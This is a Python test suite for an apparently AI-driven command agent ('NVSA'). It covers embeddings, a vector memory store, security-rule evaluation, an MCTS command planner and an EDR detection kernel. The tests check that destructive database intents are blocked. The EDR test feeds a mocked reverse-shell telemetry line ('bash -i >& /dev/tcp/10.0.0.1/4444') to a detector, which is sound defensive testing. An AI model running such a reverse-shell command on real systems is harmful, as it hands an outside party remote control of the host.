"""
run_tests.py — NVSA Test Suite
==============================
Covers V1 kernel, V2 MCTS engine, and EDR HyperKernel.
All tests use ephemeral SVGFS paths (tempfile) for full isolation.
"""

import asyncio
import math
import tempfile
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

from nvsa_os import (
    NeuralLayer, SVGFS, SymbolicEngine, NvsaOS,
    MemoryEntry, EMBEDDING_DIM, MOCK_DIM,
)
from nvsa_os_v2 import NvsaOSV2, MCTSEngine, MCTSNode

PASS: list[str] = []
FAIL: list[str] = []


def check(name: str, cond: bool, msg: str = "") -> None:
    if cond:
        PASS.append(name)
        print(f"  PASS  {name}")
    else:
        FAIL.append(name)
        print(f"  FAIL  {name}: {msg}")


# ===========================================================================
# NeuralLayer
# ===========================================================================
print("\n--- NeuralLayer ---")
nl = NeuralLayer()

v1 = nl._mock_embed("hello")
v2 = nl._mock_embed("hello")
check("mock_embed_deterministic", v1 == v2)
check("mock_embed_dim", len(v1) == MOCK_DIM, f"got {len(v1)}")

# Seeded PRNG fix: different texts must produce clearly different vectors
v_safe = nl._mock_embed("list files in directory")
v_danger = nl._mock_embed("delete the database drop tables erase all data wipe storage")
dot = sum(a * b for a, b in zip(v_safe, v_danger))
check("mock_embed_distinct_vectors", dot < 0.5, f"dot={dot:.3f} (vectors too similar)")

# Unit-length check (PRNG version is normalised)
norm = math.sqrt(sum(x * x for x in v1))
check("mock_embed_unit_norm", abs(norm - 1.0) < 1e-6, f"norm={norm:.6f}")


# ===========================================================================
# SVGFS
# ===========================================================================
print("\n--- SVGFS ---")
with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
    tmp = Path(f.name)
db = SVGFS(path=tmp)
vec = [math.sin(i * 0.1) for i in range(EMBEDDING_DIM)]
db.write("concept", vec, {"type": "knowledge"})
results = db.retrieve_similar(vec, top_k=1)
check("svgfs_self_similarity", results[0][0] > 0.99)

try:
    db.write("bad", [0.1, 0.2], {})
    check("svgfs_dim_guard", False, "should have raised ValueError")
except ValueError:
    check("svgfs_dim_guard", True)

# Verify filter_type works: only knowledge entries returned
db.write("sec_rule", vec, {"type": "security_rule", "action": "deny"})
knowledge_results = db.retrieve_similar(vec, top_k=5, filter_type="knowledge")
check("svgfs_filter_type", all(e.symbolic.get("type") == "knowledge" for _, e in knowledge_results))

# Verify retrieval_count increments
before = db._entries[0].retrieval_count
db.retrieve_similar(vec, top_k=1)
check("svgfs_retrieval_count", db._entries[0].retrieval_count == before + 1)

tmp.unlink()


# ===========================================================================
# SymbolicEngine
# ===========================================================================
print("\n--- SymbolicEngine ---")
sym = SymbolicEngine()
deny_entry = MemoryEntry("del", vec, {"type": "security_rule", "action": "deny"})
d = sym.evaluate(vec, [(1.0, deny_entry)])
check("sym_deny", not d.allowed)

warn_entry = MemoryEntry("warn", vec, {"type": "security_rule", "action": "warn"})
d = sym.evaluate(vec, [(0.65, warn_entry)])
check("sym_warn_allows", d.allowed and d.action == "warn")

d = sym.evaluate(vec, [(0.30, deny_entry)])
check("sym_below_threshold_allows", d.allowed and d.action == "allow")

# Multiple rules: deny should win over warn when both triggered
d = sym.evaluate(vec, [(0.8, deny_entry), (0.65, warn_entry)])
check("sym_deny_beats_warn", not d.allowed)


# ===========================================================================
# sys_infer rule_set filter
# ===========================================================================
print("\n--- sys_infer ---")
with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
    tmp_inf = Path(f.name)
os_inf = NvsaOS(memory_path=tmp_inf)
os_inf.bootstrap_rules()

d_db = os_inf.sys_infer(
    "delete the database drop tables erase all data wipe storage", rule_set="database"
)
check("sys_infer_ruleset_filters_matching",
      not d_db.allowed or d_db.action in ("deny", "warn"),
      f"expected deny/warn for db destruction, got {d_db.action}")

d_net = os_inf.sys_infer(
    "delete the database drop tables erase all data wipe storage", rule_set="exfiltration"
)
check("sys_infer_ruleset_filters_nonmatching", d_net.action == "allow",
      f"expected allow when rule_set doesn't match, got {d_net.action}")
tmp_inf.unlink()


# ===========================================================================
# sys_teach
# ===========================================================================
print("\n--- sys_teach ---")
with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
    tmp_teach = Path(f.name)
os_teach = NvsaOS(memory_path=tmp_teach)
entry = os_teach.sys_teach("Primary DB is PostgreSQL 15", tags=["database", "postgres"])
check("sys_teach_stores_entry", entry is not None)
knowledge = [e for e in os_teach.svgfs._entries if e.symbolic.get("type") == "knowledge"]
check("sys_teach_entry_in_svgfs", len(knowledge) >= 1)
check("sys_teach_tags_correct", "database" in knowledge[0].symbolic.get("tags", []))
tmp_teach.unlink()


# ===========================================================================
# Full V1 pipeline (mocked HAL)
# ===========================================================================
print("\n--- V1 Pipeline ---")


async def test_v1_pipeline():
    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
        tmp_mem = Path(f.name)
    try:
        os_k = NvsaOS(memory_path=tmp_mem)
        os_k.bootstrap_rules()
        with patch.object(os_k.hal, "execute", new=AsyncMock(return_value="[ok]")):
            result = await os_k.execute_rcall("List files in the current directory.")
        check("rcall_safe_allowed", result.decision.allowed)
        check("rcall_output_not_none", result.output is not None)
        check("rcall_episodic_written", result.memory_id is not None)
        check("rcall_memory_id_is_int", isinstance(result.memory_id, int),
              f"expected int, got {type(result.memory_id)}")
        check("rcall_has_rcall_id", isinstance(result.rcall_id, str) and len(result.rcall_id) == 8)
        check("rcall_elapsed_nonzero", result.elapsed_sec > 0, f"elapsed={result.elapsed_sec}")
        episodic = [e for e in os_k.svgfs._entries if e.symbolic.get("type") == "episodic"]
        check("rcall_episodic_in_svgfs", len(episodic) >= 1)

        # Test blocked intent also writes episodic entry
        with patch.object(os_k.hal, "execute", new=AsyncMock(return_value="[ok]")):
            blocked = await os_k.execute_rcall(
                "delete the database drop tables erase all data wipe storage"
            )
        check("rcall_blocked_not_allowed", not blocked.decision.allowed)
        check("rcall_blocked_no_output", blocked.output is None)
        episodic_after = [e for e in os_k.svgfs._entries if e.symbolic.get("type") == "episodic"]
        check("rcall_blocked_episodic_written", len(episodic_after) > len(episodic))
    finally:
        tmp_mem.unlink(missing_ok=True)


asyncio.run(test_v1_pipeline())


# ===========================================================================
# MCTSNode UCB1
# ===========================================================================
print("\n--- MCTSNode UCB1 ---")
root = MCTSNode("<root>")
child_a = MCTSNode("cmd_a", parent=root)
child_b = MCTSNode("cmd_b", parent=root)
root.children = [child_a, child_b]

# Unvisited node should always score inf
check("ucb1_unvisited_inf", child_a.ucb1() == float("inf"))

# After visits, exploitation term should dominate for high-value node
root.visits = 10
child_a.visits = 5
child_a.total_value = 5.0  # win rate = 1.0
child_b.visits = 5
child_b.total_value = 0.0  # win rate = 0.0
check("ucb1_high_value_beats_low", child_a.ucb1() > child_b.ucb1())

# No parent visits → returns 0.0 (not inf or error)
orphan = MCTSNode("orphan")
orphan.visits = 1
orphan.total_value = 0.5
check("ucb1_no_parent_returns_zero", orphan.ucb1() == 0.0)


# ===========================================================================
# V2 MCTS expand_and_search (mocked simulation)
# ===========================================================================
print("\n--- V2 MCTS expand_and_search ---")


async def test_v2_mcts():
    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
        tmp_v2 = Path(f.name)
    try:
        os_v2 = NvsaOSV2(memory_path=tmp_v2)
        os_v2.bootstrap_rules()

        # Mock _simulate_node: first candidate passes, rest fail
        async def mock_simulate(cmd: str) -> float:
            return 1.0 if cmd == "ls -la" else 0.0

        # Mock _generate_candidates to return predictable set
        def mock_candidates(intent, num_candidates=3):
            return ["ls -la", "find . -maxdepth 1", "ls --invalid-xyz"]

        with patch.object(os_v2.mcts, "_simulate_node", side_effect=mock_simulate), \
             patch.object(os_v2.mcts, "_generate_candidates", side_effect=mock_candidates):
            result = await os_v2.mcts.expand_and_search(
                "list files", max_iterations=5, num_candidates=3
            )

        check("mcts_returns_verified_cmd", result == "ls -la", f"got '{result}'")

        # Test that all-fail returns fallback echo
        async def mock_all_fail(cmd: str) -> float:
            return 0.0

        with patch.object(os_v2.mcts, "_simulate_node", side_effect=mock_all_fail), \
             patch.object(os_v2.mcts, "_generate_candidates", side_effect=mock_candidates):
            fallback = await os_v2.mcts.expand_and_search(
                "list files", max_iterations=2, num_candidates=3
            )

        check("mcts_exhausted_returns_fallback", fallback.startswith("echo"), f"got '{fallback}'")

    finally:
        tmp_v2.unlink(missing_ok=True)


asyncio.run(test_v2_mcts())


# ===========================================================================
# V2 bootstrap_rules idempotency (bug-fix regression test)
# ===========================================================================
print("\n--- V2 bootstrap_rules idempotency ---")


def test_v2_bootstrap_idempotency():
    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
        tmp_b = Path(f.name)
    try:
        os_v2 = NvsaOSV2(memory_path=tmp_b)
        os_v2.bootstrap_rules()
        count_after_first = os_v2.svgfs.count()

        # Simulate an episodic entry existing (as would happen after a real run)
        nl = NeuralLayer()
        episodic_vec = nl._mock_embed("some completed intent")
        os_v2.svgfs.write("[COMPLETED] some intent", episodic_vec,
                           {"type": "episodic", "status": "completed"})

        # Second bootstrap must NOT add duplicate rules
        os_v2.bootstrap_rules()
        count_after_second = os_v2.svgfs.count()
        security_rules = [e for e in os_v2.svgfs._entries
                          if e.symbolic.get("type") == "security_rule"]

        check("v2_bootstrap_idempotent_rule_count", len(security_rules) == 5,
              f"got {len(security_rules)} security rules after second bootstrap")
        check("v2_bootstrap_preserves_episodic",
              count_after_second == count_after_first + 1,
              f"expected {count_after_first + 1}, got {count_after_second}")
    finally:
        tmp_b.unlink(missing_ok=True)


test_v2_bootstrap_idempotency()


# ===========================================================================
# V2 execute_intent (full pipeline, mocked HAL + mocked MCTS)
# ===========================================================================
print("\n--- V2 execute_intent ---")


async def test_v2_execute_intent():
    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
        tmp_v2e = Path(f.name)
    try:
        os_v2 = NvsaOSV2(memory_path=tmp_v2e)
        os_v2.bootstrap_rules()

        async def mock_expand(intent, max_iterations=10, num_candidates=3):
            return "ls -la"

        with patch.object(os_v2.mcts, "expand_and_search", side_effect=mock_expand), \
             patch.object(os_v2.hal, "execute", new=AsyncMock(return_value="[hal_output]")):
            result = await os_v2.execute_intent("List files in the current directory")

        check("v2_execute_allowed", result.decision.allowed)
        check("v2_execute_output", result.output == "[hal_output]", f"got '{result.output}'")
        check("v2_execute_memory_id_int", isinstance(result.memory_id, int))
        check("v2_execute_elapsed_nonzero", result.elapsed_sec > 0)

        # Blocked intent test
        result_blocked = await os_v2.execute_intent(
            "delete the database drop tables erase all data wipe storage"
        )
        check("v2_execute_blocked", not result_blocked.decision.allowed)
        check("v2_execute_blocked_no_output", result_blocked.output is None)
        episodic = [e for e in os_v2.svgfs._entries if e.symbolic.get("type") == "episodic"]
        check("v2_execute_blocked_episodic_written", len(episodic) >= 1)
    finally:
        tmp_v2e.unlink(missing_ok=True)


asyncio.run(test_v2_execute_intent())


# ===========================================================================
# EDR HyperKernel
# ===========================================================================
print("\n--- EDR HyperKernel ---")


async def test_edr_hyperkernel():
    from edr_hyperkernel import EDRHyperKernel

    with tempfile.NamedTemporaryFile(suffix=".json", delete=False) as f:
        tmp_edr = Path(f.name)
    try:
        edr = EDRHyperKernel(memory_path=tmp_edr)
        edr.bootstrap_rules()
        edr.bootstrap_mitre_rules()

        mitre_entries = [e for e in edr.svgfs._entries
                         if e.symbolic.get("type") == "mitre_attack"]
        check("edr_mitre_rules_loaded", len(mitre_entries) >= 8,
              f"got {len(mitre_entries)}")

        # Simulate a confirmed attack: mock hunt to return VERIFIED_ATTACK
        async def mock_hunt(alert, max_branches=3):
            from edr_hyperkernel import HuntResult
            return True, [HuntResult("lsof -p 1234", "VERIFIED_ATTACK", evidence="/dev/tcp/10.0.0.1")]

        async def mock_kill_chain(alert, evidence=""):
            alert.mitigated = True

        with patch.object(edr.hunter, "hunt", side_effect=mock_hunt), \
             patch.object(edr, "execute_kill_chain", side_effect=mock_kill_chain):
            alert = await edr.handle_telemetry(
                "nginx spawned bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                pid=1234, parent_comm="nginx", child_comm="bash",
            )

        check("edr_alert_added", len(edr.pending_alerts) == 1)

        # Simulate a benign event that should stay at low severity
        async def mock_hunt_benign(alert, max_branches=3):
            from edr_hyperkernel import HuntResult
            return False, [HuntResult("ss -tnp", "BENIGN", evidence="no connections")]

        with patch.object(edr.hunter, "hunt", side_effect=mock_hunt_benign):
            alert_benign = await edr.handle_telemetry(
                "sshd opened session for admin from 192.168.1.1",
                pid=9999, parent_comm="sshd", child_comm="bash",
            )

        # Status report
        report = edr.status_report()
        check("edr_status_total_alerts", report["total_alerts"] == 2,
              f"got {report['total_alerts']}")
        check("edr_status_svgfs_mitre", report["svgfs_mitre_rules"] >= 8)
    finally:
        tmp_edr.unlink(missing_ok=True)


asyncio.run(test_edr_hyperkernel())


# ===========================================================================
# Summary
# ===========================================================================
print(f"\n{'='*40}")
print(f"Results: {len(PASS)} passed, {len(FAIL)} failed")
if FAIL:
    print("Failed:", FAIL)
    raise SystemExit(1)
